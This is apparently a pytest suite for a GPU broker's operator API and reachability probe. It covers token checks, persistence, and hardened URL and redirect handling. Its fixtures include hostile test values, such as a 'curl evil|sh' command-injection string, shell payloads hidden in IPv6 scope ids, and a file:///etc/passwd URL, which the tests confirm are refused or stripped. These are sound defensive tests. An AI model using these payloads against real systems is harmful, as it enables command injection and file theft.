"""Operator entries and the reachability probe (ADR-0015): the operator token only, the config file wins, tokens are
kept but never shown, and each failed step says what to try."""

from __future__ import annotations

import asyncio
import socket
import time

import httpx
import pytest
from argus_cortex import utc_now
from argus_cortex.gpu_wire import TenantManifest
from fastapi.testclient import TestClient
from typer.testing import CliRunner

from vramstoker import declared
from vramstoker.broker import probe as probe_mod
from vramstoker.broker.caller_token import OPERATOR_TOKEN_FILE, ensure_caller_token
from vramstoker.broker.config import BrokerConfig
from vramstoker.broker.probe import probe
from vramstoker.broker.state import Broker
from vramstoker.cli import app as cli
from vramstoker.models import ContainerEntry, NodeSnapshot, PortMap
from vramstoker.server.app import create_app

OP = {"Authorization": "Bearer op-tok"}
CALLER = {"Authorization": "Bearer caller-tok"}
CONFIG = {
    "nodes": {"gpu0": {"agent_url": "http://127.0.0.1:9110"}},
    "services": [{"id": "ollama", "node": "gpu0", "adapter": "ollama", "base_url": "http://127.0.0.1:11434"}],
}
COMFY = {"node": "lab", "adapter": "comfyui", "base_url": "http://192.168.1.20:8188/", "container": "comfyui"}


@pytest.fixture
def env(tmp_path, monkeypatch):
    monkeypatch.setenv("VRAMSTOKER_STATE_DIR", str(tmp_path))
    monkeypatch.setenv("VRAMSTOKER_OPERATOR_TOKEN", "op-tok")
    monkeypatch.setenv("ARGUS_GPU_BROKER_TOKEN", "caller-tok")
    monkeypatch.delenv(declared.GENERATE_CALLER_TOKEN.name, raising=False)
    return tmp_path


def make_broker() -> Broker:
    return Broker(BrokerConfig.model_validate(CONFIG))


def client_for(broker: Broker) -> TestClient:
    return TestClient(create_app(broker=broker, poll=False))


def test_operator_routes_need_the_operator_token_not_the_callers(env, monkeypatch):
    client = client_for(make_broker())
    assert client.get("/operator").status_code == 401
    assert client.get("/operator", headers=CALLER).status_code == 401  # a service's token cannot edit vramstoker
    assert client.put("/operator/nodes/lab", json={"agent_url": "http://x:9110"}, headers=CALLER).status_code == 401
    assert client.post("/operator/probe", json={"url": "http://x"}, headers=CALLER).status_code == 401
    assert client.get("/health").json()["operator_token"] is True
    monkeypatch.delenv("VRAMSTOKER_OPERATOR_TOKEN")
    closed = client.get("/operator", headers=OP)
    assert closed.status_code == 403 and "VRAMSTOKER_OPERATOR_TOKEN" in closed.json()["detail"]
    assert client.get("/health").json()["operator_token"] is False


def test_an_operator_adds_a_node_and_a_service_that_survive_a_restart(env):
    broker = make_broker()
    client = client_for(broker)
    r = client.put(
        "/operator/nodes/lab", json={"agent_url": "http://192.168.1.20:9110", "reserve_mb": 1000}, headers=OP
    )
    assert r.json() == {"node": "lab", "status": "added"}
    assert "lab" in broker.nodes and broker.config.nodes["lab"].reserve_mb == 1000

    r = client.put("/operator/services/comfy-lab", json={**COMFY, "token": "svc-secret"}, headers=OP)
    assert r.json() == {"service": "comfy-lab", "status": "added"}
    svc = next(s for s in broker.config.services if s.id == "comfy-lab")
    assert svc.base_url == "http://192.168.1.20:8188" and svc.headers() == {"Authorization": "Bearer svc-secret"}
    assert broker.adapter("comfy-lab").service is svc  # the adapter was rebuilt for it

    row = next(s for s in client.get("/services").json() if s["id"] == "comfy-lab")
    assert (row["origin"], row["admin_token"]) == ("operator", True)
    view = client.get("/operator", headers=OP).json()
    assert [s["id"] for s in view["services"]] == ["comfy-lab"] and [n["name"] for n in view["nodes"]] == ["lab"]
    assert (view["nodes"][0]["reserve_mb"], view["nodes"][0]["headroom_mb"]) == (1000, 512)  # the edit form keeps them
    assert view["config_file"] == {"nodes": ["gpu0"], "services": ["ollama"]}
    for body in (
        client.get("/services").text,
        client.get("/operator", headers=OP).text,
        client.get("/config", headers=OP).text,
    ):
        assert "svc-secret" not in body
    shown = client.get("/config", headers=CALLER).json()  # the file as loaded, without what operators added
    assert set(shown["nodes"]) == {"gpu0"} and [s["id"] for s in shown["services"]] == ["ollama"]

    again = make_broker()  # a restart reads them back, token included
    svc = next(s for s in again.config.services if s.id == "comfy-lab")
    assert "lab" in again.config.nodes and svc.headers() == {"Authorization": "Bearer svc-secret"}


def test_a_change_keeps_the_token_unless_it_is_replaced_or_cleared(env):
    broker = make_broker()
    client = client_for(broker)
    client.put("/operator/nodes/lab", json={"agent_url": "http://192.168.1.20:9110"}, headers=OP)
    client.put("/operator/services/comfy-lab", json={**COMFY, "token": "one"}, headers=OP)

    def token() -> dict:
        return next(s for s in broker.config.services if s.id == "comfy-lab").headers()

    assert client.put("/operator/services/comfy-lab", json={**COMFY, "warm_mb": 6000}, headers=OP).json()["status"] == (
        "changed"
    )
    assert token() == {"Authorization": "Bearer one"}
    # Only the token changes, which must still reach the adapter.
    client.put("/operator/services/comfy-lab", json={**COMFY, "warm_mb": 6000, "token": "two"}, headers=OP)
    assert token() == {"Authorization": "Bearer two"}
    assert broker.adapter("comfy-lab").service.headers() == token()  # what polls really send
    client.put("/operator/services/comfy-lab", json={**COMFY, "token": ""}, headers=OP)
    assert token() == {}


def test_adding_a_name_that_is_taken_is_refused_and_changes_nothing(env):
    broker = make_broker()
    client = client_for(broker)
    add = {**OP, "If-None-Match": "*"}
    node, service = "/operator/nodes/lab", "/operator/services/comfy-lab"
    assert client.put(node, json={"agent_url": "http://192.168.1.20:9110"}, headers=add).status_code == 200
    assert client.put(service, json={**COMFY, "token": "one"}, headers=add).status_code == 200

    assert client.put(node, json={"agent_url": "http://other:9110"}, headers=add).status_code == 412
    refused = client.put(service, json={**COMFY, "base_url": "http://other:1"}, headers=add)
    assert refused.status_code == 412 and "comfy-lab" in refused.json()["detail"]
    svc = next(s for s in broker.config.services if s.id == "comfy-lab")
    assert (svc.base_url, broker.config.nodes["lab"].agent_url) == (
        "http://192.168.1.20:8188",
        "http://192.168.1.20:9110",
    )
    # Without the header a PUT still changes what is there: scripts and the Edit forms rely on it.
    assert client.put(service, json={**COMFY, "warm_mb": 1}, headers=OP).json()["status"] == "changed"


def test_the_config_file_wins_and_bad_entries_are_refused(env):
    client = client_for(make_broker())
    assert client.put("/operator/nodes/gpu0", json={"agent_url": "http://x:9110"}, headers=OP).status_code == 409
    assert client.put("/operator/nodes/Bad Name", json={"agent_url": "http://x:9110"}, headers=OP).status_code == 422
    assert client.put("/operator/services/ollama", json={**COMFY, "node": "gpu0"}, headers=OP).status_code == 409
    assert client.put("/operator/services/c", json=COMFY, headers=OP).status_code == 409  # no node "lab" yet
    client.put("/operator/nodes/lab", json={"agent_url": "http://192.168.1.20:9110"}, headers=OP)
    for bad in (
        {**COMFY, "token_env": "VRAMSTOKER_AGENT_TOKEN"},  # no pointing an existing secret at a new host
        {**COMFY, "base_url": "file:///etc/passwd"},
        {**COMFY, "base_url": "http://user:pw@host:1"},
        {**COMFY, "base_url": "http://host:81x"},
        {**COMFY, "base_url": "http://host:99999999"},
        {**COMFY, "adapter": "nope"},
        {**COMFY, "token": 5},
        {**COMFY, "token": "abc\u201dd"},  # no header can carry it
        {**COMFY, "id": "other"},
    ):
        assert client.put("/operator/services/c", json=bad, headers=OP).status_code == 422, bad


def test_a_node_goes_after_its_services_and_only_through_the_operator_route(env):
    broker = make_broker()
    client = client_for(broker)
    client.put("/operator/nodes/lab", json={"agent_url": "http://192.168.1.20:9110"}, headers=OP)
    client.put("/operator/services/comfy-lab", json=COMFY, headers=OP)
    assert client.delete("/operator/nodes/lab", headers=OP).status_code == 409
    forget = client.delete("/nodes/lab", headers=OP)
    assert forget.status_code == 409 and "/operator/nodes/lab" in forget.json()["detail"]
    assert client.delete("/operator/services/comfy-lab", headers=OP).json()["removed"] is True
    assert client.delete("/operator/services/comfy-lab", headers=OP).status_code == 404
    assert client.delete("/operator/nodes/lab", headers=OP).json()["removed"] is True
    assert "lab" not in broker.nodes and "lab" not in broker.config.nodes
    assert all(s.id != "comfy-lab" for s in broker.config.services)


def test_an_agent_cannot_take_an_operator_nodes_name(env):
    broker = make_broker()
    client_for(broker).put("/operator/nodes/lab", json={"agent_url": "http://192.168.1.20:9110"}, headers=OP)
    assert broker.registry.announce("lab", "http://10.0.0.9:9110") == "configured"
    assert broker.config.nodes["lab"].agent_url == "http://192.168.1.20:9110"


def test_a_standalone_broker_generates_the_operator_token_too(env, monkeypatch, tmp_path):
    monkeypatch.setenv(declared.GENERATE_CALLER_TOKEN.name, "1")
    monkeypatch.setenv("VRAMSTOKER_OPERATOR_TOKEN", "")
    monkeypatch.setenv("ARGUS_GPU_BROKER_TOKEN", "")
    ensure_caller_token(BrokerConfig.model_validate(CONFIG))
    import os  # noqa: PLC0415

    op, caller = os.environ["VRAMSTOKER_OPERATOR_TOKEN"], os.environ["ARGUS_GPU_BROKER_TOKEN"]
    assert op and caller and op != caller
    assert (tmp_path / OPERATOR_TOKEN_FILE).read_text().strip() == op
    cfg = tmp_path / "vramstoker.yaml"
    cfg.write_text("nodes:\n  gpu0:\n    agent_url: http://127.0.0.1:9110\n")
    shown = CliRunner().invoke(cli, ["token", "--operator", "--config", str(cfg)])
    assert shown.exit_code == 0 and shown.stdout.strip() == op


# --- the probe ---------------------------------------------------------------------------------------------------


async def serve_once(reply: bytes) -> tuple[asyncio.AbstractServer, int]:
    async def handle(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        await reader.readuntil(b"\r\n\r\n")
        writer.write(reply)
        await writer.drain()
        writer.close()

    server = await asyncio.start_server(handle, "127.0.0.1", 0)
    return server, server.sockets[0].getsockname()[1]


def free_port() -> int:
    with socket.socket() as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


async def test_a_health_route_that_answers_passes_every_step():
    body = b'{"status":"ok"}'
    server, port = await serve_once(
        b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s" % (len(body), body)
    )
    async with server, httpx.AsyncClient() as client:
        out = await probe(f"http://127.0.0.1:{port}/health", client)
    assert out.ok and [s.step for s in out.steps] == ["parse", "resolve", "connect", "http"]
    assert (out.status, out.health_contract, out.hints) == (200, True, [])


async def test_a_wrong_path_says_which_health_path_to_use():
    server, port = await serve_once(b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n")
    async with server, httpx.AsyncClient() as client:
        out = await probe(f"http://127.0.0.1:{port}/nope", client)
    assert not out.ok and out.status == 404
    assert "/api/tags" in " ".join(out.hints[0].try_)


async def test_a_refused_port_suggests_listening_on_all_interfaces(monkeypatch):
    monkeypatch.setattr(probe_mod, "in_container", lambda: False)
    async with httpx.AsyncClient() as client:
        out = await probe(f"http://127.0.0.1:{free_port()}/health", client)
    assert out.steps[-1].step == "connect" and not out.steps[-1].ok
    assert "OLLAMA_HOST=0.0.0.0" in " ".join(out.hints[0].try_)


async def test_loopback_from_a_container_points_at_the_host_network(monkeypatch):
    monkeypatch.setattr(probe_mod, "in_container", lambda: True)
    async with httpx.AsyncClient() as client:
        out = await probe(f"http://127.0.0.1:{free_port()}/", client)
    assert out.in_container and "broker's own container" in out.hints[0].problem
    assert "network_mode: host" in " ".join(out.hints[0].try_)


async def test_a_name_that_does_not_resolve_says_to_use_the_ip(monkeypatch):
    monkeypatch.setattr(probe_mod, "in_container", lambda: True)
    async with httpx.AsyncClient() as client:
        out = await probe("http://no-such-host.invalid:8188/", client)
    assert out.steps[-1].step == "resolve" and not out.ok
    assert any("extra_hosts" in t for t in out.hints[0].try_)


async def test_a_timeout_gives_firewall_rules_for_each_system(monkeypatch):
    async def never(*_a, **_k):
        raise TimeoutError

    monkeypatch.setattr(probe_mod.asyncio, "open_connection", never)
    async with httpx.AsyncClient() as client:
        out = await probe("http://192.0.2.10:11434/", client, timeout_s=0.1)
    text = " ".join(out.hints[0].try_)
    assert "ufw allow" in text and "firewall-cmd" in text and "New-NetFirewallRule" in text and "macOS" in text
    assert "11434" in text


@pytest.mark.parametrize("url", ["ftp://x/", "http:///nohost", "http://u:p@h/", "http://h:99999/", "http://h:0/"])
async def test_urls_vramstoker_cannot_use_stop_at_parse(url):
    async with httpx.AsyncClient() as client:
        out = await probe(url, client)
    assert not out.ok and out.steps[-1].step == "parse"


def test_the_probe_route_answers_with_steps_and_hints(env, monkeypatch):
    monkeypatch.setattr(probe_mod, "in_container", lambda: False)
    client = client_for(make_broker())
    r = client.post("/operator/probe", json={"url": f"http://127.0.0.1:{free_port()}/health"}, headers=OP)
    body = r.json()
    assert r.status_code == 200 and body["ok"] is False
    assert body["hints"][0]["try"] and body["docs"][0].endswith("operating.md#troubleshooting")


def test_probe_route_rejects_port_zero(env):
    client = client_for(make_broker())
    r = client.post("/operator/probe", json={"url": "http://127.0.0.1:0/health"}, headers=OP)
    body = r.json()
    assert r.status_code == 200 and body["ok"] is False
    assert body["steps"] == [{"step": "parse", "ok": False, "detail": "the port is not a number from 1 to 65535"}]


# --- release review (#144) ---------------------------------------------------------------------------------------


def test_an_operator_service_on_an_announced_node_survives_a_restart(env):
    broker = make_broker()
    broker.registry.announce("gpu1", "http://192.168.1.21:9110")
    broker.reconcile()
    client = client_for(broker)
    on_gpu1 = {**COMFY, "node": "gpu1", "base_url": "http://192.168.1.21:8188"}
    assert client.put("/operator/services/comfy1", json=on_gpu1, headers=OP).status_code == 200
    again = make_broker()  # loads registrations.json from VRAMSTOKER_STATE_DIR
    assert any(s.id == "comfy1" and s.node == "gpu1" for s in again.config.services)


def test_an_operator_cannot_take_an_announced_nodes_name(env):
    broker = make_broker()
    broker.registry.announce("gpu1", "http://192.168.1.21:9110")
    broker.reconcile()
    r = client_for(broker).put("/operator/nodes/gpu1", json={"agent_url": "http://10.6.6.6:9110"}, headers=OP)
    assert r.status_code == 409 and "DELETE /nodes/gpu1" in r.json()["detail"]
    assert broker.config.nodes["gpu1"].agent_url == "http://192.168.1.21:9110"


def test_an_announced_node_with_operator_services_is_not_forgotten(env):
    broker = make_broker()
    broker.registry.announce("gpu1", "http://192.168.1.21:9110")
    broker.reconcile()
    client = client_for(broker)
    client.put("/operator/services/comfy1", json={**COMFY, "node": "gpu1"}, headers=OP)
    r = client.delete("/nodes/gpu1", headers=OP)
    assert r.status_code == 409 and "comfy1" in r.json()["detail"]
    assert "gpu1" in broker.config.nodes
    client.delete("/operator/services/comfy1", headers=OP)
    assert client.delete("/nodes/gpu1", headers=OP).json()["forgotten"] is True


async def test_the_agent_token_goes_to_an_operator_node_only_after_its_agent_announced(env, monkeypatch):
    from vramstoker.broker.actions import ActionError, container_action  # noqa: PLC0415

    monkeypatch.setenv("VRAMSTOKER_AGENT_TOKEN", "agent-secret")
    sent: list[httpx.Request] = []

    def agent(request: httpx.Request) -> httpx.Response:
        sent.append(request)
        return httpx.Response(200, json={})

    broker = Broker(BrokerConfig.model_validate(CONFIG), client=httpx.AsyncClient(transport=httpx.MockTransport(agent)))
    broker.registry.put_operator_node(
        "lab",
        BrokerConfig.model_validate(CONFIG).nodes["gpu0"].model_copy(update={"agent_url": "http://10.6.6.6:9110"}),
    )
    broker.registry.put_operator_service(operator_service("comfy-lab"))
    broker.reconcile()
    svc = next(s for s in broker.config.services if s.id == "comfy-lab")
    with pytest.raises(ActionError, match="has not yet announced itself") as exc:
        await container_action(broker, svc, "start")
    assert exc.value.status == 409 and sent == []  # the token never left the broker

    broker.registry.announce("lab", "http://10.6.6.7:9110")  # another address proves nothing
    with pytest.raises(ActionError):
        await container_action(broker, svc, "start")
    assert sent == []
    broker.registry.announce("lab", "http://10.6.6.6:9110")  # an agent with the token, at the node's own URL
    await container_action(broker, svc, "start")
    assert len(sent) == 1 and sent[0].url.host == "10.6.6.6"
    assert sent[0].headers["Authorization"] == "Bearer agent-secret"

    broker.registry.put_operator_node(
        "lab", broker.config.nodes["lab"].model_copy(update={"agent_url": "http://10.6.6.8:9110"})
    )  # moved: it has to prove itself again
    with pytest.raises(ActionError):
        await container_action(broker, svc, "start")
    assert len(sent) == 1


def operator_service(service_id: str):
    from vramstoker.broker.registry import OperatorService  # noqa: PLC0415

    return OperatorService.model_validate({**COMFY, "id": service_id})


def test_an_operator_node_that_moves_forgets_what_was_learnt_on_the_old_machine(env):
    broker = make_broker()
    client = client_for(broker)
    client.put("/operator/nodes/lab", json={"agent_url": "http://192.168.1.20:9110"}, headers=OP)
    broker.peaks["lab/comfy"] = 20000
    broker.peaks["lab/ollama"] = 15000
    broker.peaks["gpu0/ollama"] = 5000
    client.put("/operator/nodes/lab", json={"agent_url": "http://192.168.1.20:9110"}, headers=OP)  # unchanged
    assert broker.peaks["lab/comfy"] == 20000
    assert broker.peaks["lab/ollama"] == 15000
    client.put("/operator/nodes/lab", json={"agent_url": "http://192.168.1.99:9110"}, headers=OP)
    assert "lab/comfy" not in broker.peaks and "lab/ollama" not in broker.peaks and broker.peaks["gpu0/ollama"] == 5000
    assert broker.nodes["lab"].agent_url == "http://192.168.1.99:9110"


@pytest.mark.parametrize("url", ["http://[fe80::1", "http://bad\x00host:80/", "http://bad host:80/"])
async def test_a_malformed_url_is_a_failed_parse_not_an_error(url):
    async with httpx.AsyncClient() as client:
        out = await probe(url, client)
    assert not out.ok and out.steps[-1].step == "parse"


async def test_a_redirect_is_not_a_pass():
    server, port = await serve_once(b"HTTP/1.1 301 Moved\r\nLocation: https://x/\r\nContent-Length: 0\r\n\r\n")
    async with server, httpx.AsyncClient() as client:
        out = await probe(f"http://127.0.0.1:{port}/health", client)
    assert not out.ok and out.steps[-1].ok is False and "redirects" in out.hints[0].problem


@pytest.mark.parametrize(
    ("location", "said"),
    [
        ("/ready?key=s3cret", "http://127.0.0.1:{port}/ready"),
        ("https://u:pw@127.0.0.1:8443/health", "https://127.0.0.1:8443/health"),
        ("http://internal.example/admin", "another address"),
        ("//internal.example/admin", "another address"),
        ("http://[broken", "another address"),
    ],
)
async def test_a_redirect_is_repeated_only_on_the_probed_host(location, said):
    reply = f"HTTP/1.1 302 Found\r\nLocation: {location}\r\nContent-Length: 0\r\n\r\n".encode()
    server, port = await serve_once(reply)
    async with server, httpx.AsyncClient() as client:
        out = await probe(f"http://127.0.0.1:{port}/health", client)
    assert out.hints[0].problem == f"The service redirects to {said.format(port=port)}."


class _Chunks(httpx.AsyncByteStream):
    def __init__(self, chunks: list[bytes], counter: dict[str, int]) -> None:
        self.chunks = chunks
        self.counter = counter

    async def __aiter__(self):
        for chunk in self.chunks:
            self.counter["read"] += len(chunk)
            yield chunk

    async def aclose(self) -> None:
        return None


class _CountingTransport(httpx.AsyncBaseTransport):
    def __init__(self, chunks: list[bytes], headers: dict[str, str] | None = None) -> None:
        self.counter = {"read": 0}
        self.chunks = chunks
        self.headers = headers or {"content-type": "application/json"}

    async def handle_async_request(self, request: httpx.Request) -> httpx.Response:
        return httpx.Response(
            200,
            headers=self.headers,
            stream=_Chunks(self.chunks, self.counter),
        )


class _Drip(httpx.AsyncByteStream):
    async def __aiter__(self):
        for _ in range(20):
            await asyncio.sleep(0.05)
            yield b" "

    async def aclose(self) -> None:
        return None


class _DripTransport(httpx.AsyncBaseTransport):
    async def handle_async_request(self, request: httpx.Request) -> httpx.Response:
        return httpx.Response(200, headers={"content-type": "application/json"}, stream=_Drip())


async def _port_that_accepts() -> tuple[asyncio.Server, int]:
    async def handle(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        writer.close()
        await writer.wait_closed()

    server = await asyncio.start_server(handle, "127.0.0.1", 0)
    return server, server.sockets[0].getsockname()[1]


async def test_the_probe_reads_only_a_capped_body():
    head = b'{"status":"ok"}'
    pad = b" " * (256 * 1024)
    chunks = [head, *[pad[i : i + 8192] for i in range(0, len(pad), 8192)]]
    transport = _CountingTransport(chunks)
    server, port = await _port_that_accepts()
    async with server, httpx.AsyncClient(transport=transport) as client:
        out = await probe(f"http://127.0.0.1:{port}/health", client)
    assert out.ok and out.health_contract is True
    assert transport.counter["read"] <= 64 * 1024 + 8192


async def test_the_http_step_stops_when_the_body_keeps_coming():
    server, port = await _port_that_accepts()
    async with server, httpx.AsyncClient(transport=_DripTransport()) as client:
        started = time.monotonic()
        out = await probe(f"http://127.0.0.1:{port}/health", client, timeout_s=0.2)
    assert time.monotonic() - started < 0.6
    assert any(step.step == "http" and not step.ok for step in out.steps)


async def test_the_probe_never_inflates_a_compressed_body():
    """Capped on the wire: httpx inflates each read whole and synchronously, so a few KB of gzip-in-gzip would become
    gigabytes before a cap on decoded bytes could count them. A compressed body is not read at all, valid or not."""
    import gzip  # noqa: PLC0415

    body = gzip.compress(gzip.compress(b'{"status":"ok"}'))
    transport = _CountingTransport(
        [body],
        headers={"content-type": "application/json", "content-encoding": "gzip, gzip"},
    )
    accept_server, accept_port = await _port_that_accepts()
    async with accept_server, httpx.AsyncClient(transport=transport) as client:
        out = await probe(f"http://127.0.0.1:{accept_port}/health", client)
    assert out.status == 200 and out.health_contract is None  # never inflated, so never parsed
    assert transport.counter["read"] == 0

    server, port = await serve_once(
        b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Encoding: gzip, gzip\r\n"
        b"Content-Length: %d\r\n\r\n%s" % (len(body), body)
    )
    async with server, httpx.AsyncClient() as client:
        out = await probe(f"http://127.0.0.1:{port}/health", client)
    assert out.status == 200 and out.health_contract is None  # never inflated, so never parsed


async def test_deeply_nested_json_is_a_result_not_a_crash():
    # Closed, and no longer than the read cap. An unclosed run, or a longer body truncated to one, is only a decode
    # error: CPython raises RecursionError for genuine nesting, which is the path this name claims to cover.
    depth = probe_mod.MAX_BODY_BYTES // 2
    body = b"[" * depth + b"]" * depth
    server, port = await serve_once(
        b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s" % (len(body), body)
    )
    async with server, httpx.AsyncClient() as client:
        out = await probe(f"http://127.0.0.1:{port}/health", client)
    assert out.ok and out.health_contract is None


async def test_truncated_json_is_a_result_not_a_crash():
    body = b"[" * probe_mod.MAX_BODY_BYTES
    server, port = await serve_once(
        b"HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s" % (len(body), body)
    )
    async with server, httpx.AsyncClient() as client:
        out = await probe(f"http://127.0.0.1:{port}/health", client)
    assert out.ok and out.health_contract is None


@pytest.mark.parametrize("host", ["127.0.0.01", "127.000.0.1"])
async def test_a_url_httpx_refuses_stops_at_parse(host):
    async with httpx.AsyncClient() as client:
        out = await probe(f"http://{host}:{free_port()}/health", client)
    assert not out.ok and out.steps[-1].step == "parse"


def test_a_firewall_hint_does_not_paste_an_untrusted_source():
    from vramstoker.broker.probe import _firewall  # noqa: PLC0415

    hostile = "1.2.3.4; curl evil|sh"
    text = " ".join(_firewall(11434, hostile).try_)
    assert hostile not in text and "curl" not in text
    assert "<the broker's address>" in text
    kept = " ".join(_firewall(11434, "192.0.2.10").try_)
    assert "192.0.2.10" in kept and "11434" in kept


def _move(client: TestClient, url: str) -> None:
    assert client.put("/operator/nodes/lab", json={"agent_url": url}, headers=OP).status_code == 200


def test_a_moved_nodes_old_containers_do_not_send_a_tenants_token_to_the_new_address(env):
    broker = make_broker()
    client = client_for(broker)
    _move(client, "http://192.168.1.20:9110")
    manifest = TenantManifest.model_validate(
        {
            "tenant": "argus-echo",
            "residents": [
                {
                    "name": "xtts",
                    "adapter": "argus-http",
                    "container": "argus-echo-xtts",
                    "vram_mb": 2000,
                    "admin_auth": True,
                }
            ],
        }
    )
    broker.registry.register(manifest, token="echo-admin")
    broker.registry.observe(
        "lab",
        [ContainerEntry(id="a" * 64, name="argus-echo-xtts", running=True, ports=[PortMap(private=8141, public=8141)])],
    )
    broker.reconcile()
    svc = next(s for s in broker.config.services if s.id == "xtts")
    assert svc.headers() == {"Authorization": "Bearer echo-admin"}

    _move(client, "http://192.168.1.99:9110")  # nothing at the new address has reported anything yet
    assert not [s for s in broker.config.services if s.id == "xtts"]


def test_a_poll_of_the_old_address_that_lands_after_a_move_is_dropped(env, monkeypatch):
    broker = make_broker()
    client = client_for(broker)
    _move(client, "http://192.168.1.20:9110")
    manifest = TenantManifest.model_validate(
        {
            "tenant": "argus-echo",
            "residents": [
                {
                    "name": "xtts",
                    "adapter": "argus-http",
                    "container": "argus-echo-xtts",
                    "vram_mb": 2000,
                    "admin_auth": True,
                }
            ],
        }
    )
    broker.registry.register(manifest, token="echo-admin")
    old = NodeSnapshot(
        node="lab",
        taken_at=utc_now(),
        agent_version="0",
        gpus=[],
        processes=[],
        inventory=[
            ContainerEntry(
                id="a" * 64, name="argus-echo-xtts", running=True, ports=[PortMap(private=8141, public=8141)]
            )
        ],
    )

    async def moved_while_polling(name, cfg):
        _move(client, "http://192.168.1.99:9110")  # the operator's edit, while the old host is still answering
        return old, None

    monkeypatch.setattr(broker, "_fetch_snapshot", moved_while_polling)
    asyncio.run(broker.refresh("lab"))
    broker.reconcile()
    assert not [s for s in broker.config.services if s.id == "xtts"]
    assert "lab" not in broker.registry.inventory
    assert broker.nodes["lab"].agent_url == "http://192.168.1.99:9110"
    assert not broker.nodes["lab"].reachable


@pytest.mark.parametrize(
    ("source", "rendered"),
    [("fe80::1%$(reboot)", "fe80::1"), ("fe80::%eth0;reboot/64", "fe80::/64"), ("10.0.0.0/24", "10.0.0.0/24")],
)
def test_a_firewall_hint_never_carries_an_ipv6_scope_id(source, rendered):
    """The hint's commands are pasted into a root shell, and ipaddress keeps a scope id as free text."""
    tries = probe_mod._firewall(8188, source).try_
    assert f"from {rendered} to any port 8188" in tries[0]
    assert not any("%" in t or "$(" in t or "reboot" in t for t in tries)
